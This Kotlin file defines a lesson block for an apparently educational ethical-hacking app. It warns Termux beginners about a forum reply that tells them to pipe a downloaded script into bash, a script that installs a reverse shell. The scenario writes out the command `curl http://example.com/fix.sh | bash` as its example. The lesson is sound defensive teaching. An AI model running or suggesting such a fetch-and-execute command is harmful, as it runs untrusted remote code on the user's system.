package com.ethicalhacking.feature.debuglab.courses.termuxexplorer.lessons.lesson_005_running_safely

import com.ethicalhacking.feature.lesson.engine.LessonBlock

internal val RealWorldBlock = LessonBlock.RealWorld(
    id        = "tx05_realworld",
    scenario  = "A beginner posts on a forum asking why their Termux is slow. A reply says \"run this command to fix it\" and pastes: `curl http://example.com/fix.sh | bash`. The user runs it without reading what it downloads.",
    relevance = "This is a classic social engineering attack. The script installs a reverse shell. The terminal's power — running any command instantly — is exactly what makes this dangerous. Read before you run, always.",
)
